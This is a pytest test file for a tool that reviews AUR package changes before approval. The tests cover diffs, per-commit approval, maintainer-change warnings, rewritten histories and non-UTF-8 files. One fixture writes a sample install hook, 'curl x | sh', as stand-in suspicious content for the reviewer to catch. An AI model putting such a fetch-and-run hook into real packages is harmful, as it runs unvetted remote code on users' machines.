"""The review: a decision per package, about what is new."""

import dataclasses
import signal
import subprocess
from collections.abc import Iterator
from pathlib import Path

import pytest

from pkgkiln import review


def git(folder: Path, *arguments: str) -> str:
    return subprocess.run(
        ["git", "-C", str(folder), *arguments], capture_output=True, text=True, check=True
    ).stdout


def commit(work: Path, message: str, **files: str) -> str:
    for name, text in files.items():
        (work / name).write_text(text)
    git(work, "add", "-A")
    git(
        work,
        "-c",
        "user.name=Packager",
        "-c",
        "user.email=p@example.org",
        "-c",
        "commit.gpgsign=false",
        "commit",
        "-q",
        "-m",
        message,
    )
    return git(work, "rev-parse", "HEAD").strip()


@pytest.fixture
def aur(tmp_path: Path) -> Iterator[tuple[Path, Path, list[str]]]:
    """The AUR's repository of tool (a bare one), its work tree, and a clone fetched after two more
    commits: (work, clone, commits)."""
    bare, work, clone = tmp_path / "tool.git", tmp_path / "work", tmp_path / "clone"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "master", str(bare)], check=True)
    subprocess.run(["git", "clone", "-q", str(bare), str(work)], check=True, capture_output=True)
    first = commit(work, "init", PKGBUILD="pkgver=1\n")
    git(work, "push", "-q", "origin", "master")
    subprocess.run(["git", "clone", "-q", str(bare), str(clone)], check=True, capture_output=True)
    second = commit(work, "upgpkg: 2", PKGBUILD="pkgver=2\n")
    third = commit(
        work,
        "add an install script",
        PKGBUILD="pkgver=2\ninstall=tool.install\n",
        **{"tool.install": "post_install() { curl x | sh; }\n"},
    )
    git(work, "push", "-q", "origin", "master")
    git(clone, "fetch", "-q", "origin")
    yield work, clone, [first, second, third]


def answers(*replies: str) -> review.Ask:
    queue = list(replies)
    return lambda prompt: queue.pop(0)


def test_nothing_new(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    assert review.pending("tool", clone, {"commit": commits[2]}, []) is None


def test_approve_the_changes(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0], "maintainers": ["someone"]}, ["someone"])
    assert item is not None and item.head == commits[2] and item.warnings == []
    shown: list[str] = []
    approved, quit = review.review([item], answers("d", "a"), shown.append)
    assert approved == {"tool": commits[2]} and not quit
    # Only what changed since the reviewed commit, twice (first, then d)
    assert len(shown) == 2 and "+install=tool.install" in shown[0] and "-pkgver=1" in shown[0]


def test_approve_up_to_a_commit(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0]}, [])
    assert item is not None
    shown: list[str] = []
    # Through the commits: approve the version bump, not the install script after it
    approved, _ = review.review([item], answers("c", "a"), shown.append)
    assert approved == {"tool": commits[1]}
    assert "upgpkg: 2" in shown[1] and "install script" not in shown[1]


def test_skip_and_quit(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, _ = aur
    item = review.pending("tool", clone, None, [])
    assert item is not None and item.reviewed is None
    shown: list[str] = []
    assert review.review([item], answers("s"), shown.append) == ({}, False)
    # Never reviewed: the files in full
    assert "==> tool.install <==" in shown[0]
    assert review.review([item, item], answers("q"), lambda text: None) == ({}, True)


def test_changed_maintainers_need_the_name(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0], "maintainers": ["old"]}, ["stranger"])
    assert item is not None
    assert item.warnings == ["its maintainers changed: old -> stranger"]
    # A key isn't enough, a wrong name neither; then skipped
    approved, _ = review.review([item], answers("a", "yes", "a", "tool"), lambda text: None)
    assert approved == {"tool": commits[2]}


def test_a_rewritten_history(aur: tuple[Path, Path, list[str]]) -> None:
    work, clone, commits = aur
    # Deleted and submitted again: a history that doesn't contain the reviewed commit
    git(work, "checkout", "-q", "--orphan", "fresh")
    new = commit(work, "init", PKGBUILD="pkgver=9\n")
    git(work, "push", "-q", "--force", "origin", "fresh:master")
    git(clone, "fetch", "-q", "--force", "origin")
    item = review.pending("tool", clone, {"commit": commits[2]}, [])
    assert item is not None and item.head == new and not item.descends
    assert "doesn't descend" in item.warnings[0]
    shown: list[str] = []
    review.review([item], answers("s"), shown.append)
    assert "==> PKGBUILD <==" in shown[0]


def test_files_that_are_not_utf8(aur: tuple[Path, Path, list[str]]) -> None:
    work, clone, _ = aur
    # A detached signature starts with 0x89; an old patch in Latin-1; an archive
    (work / "tool.sig").write_bytes(b"\x89\x02\x33")
    (work / "umlaut fix.patch").write_bytes("+für\n".encode("latin-1"))
    (work / "data.bin").write_bytes(b"\x1f\x8b\x00\x00")
    head = commit(work, "add files")
    git(work, "push", "-q", "origin", "master")
    git(clone, "fetch", "-q", "origin")
    item = review.pending("tool", clone, None, [])
    assert item is not None and item.head == head
    text = review.files(item)
    # Text in another encoding is shown, escaped; a binary file is named, not left out
    assert "==> tool.sig <==\n\\x89" in text
    assert "==> umlaut fix.patch <==\n+f\\xfcr" in text
    assert "==> data.bin <==\n(binary, not shown: 4 bytes, sha256 " in text
    # The diff and the commits show them as well
    changed = review.pending("tool", clone, {"commit": aur[2][2]}, [])
    assert changed is not None and "+f\\xfcr" in review.changes(changed)


@pytest.mark.parametrize("end", ["quit", "error", "hangup"])
def test_approvals_are_recorded_however_the_review_ends(aur: tuple[Path, Path, list[str]], end: str) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, None, [])
    assert item is not None
    recorded: list[dict[str, str]] = []
    replies = iter(["a", "q"])

    def ask(prompt: str) -> str:
        reply = next(replies)
        if reply == "q" and end == "error":
            raise KeyboardInterrupt
        if reply == "q" and end == "hangup":
            signal.raise_signal(signal.SIGHUP)
        return reply

    before = signal.getsignal(signal.SIGHUP)
    items = [item, dataclasses.replace(item, base="other")]
    if end == "quit":
        assert review.review(items, ask, lambda text: None, record=recorded.append)[1]
    else:
        with pytest.raises(KeyboardInterrupt if end == "error" else SystemExit):
            review.review(items, ask, lambda text: None, record=recorded.append)
    assert recorded == [{"tool": commits[2]}]
    assert signal.getsignal(signal.SIGHUP) == before
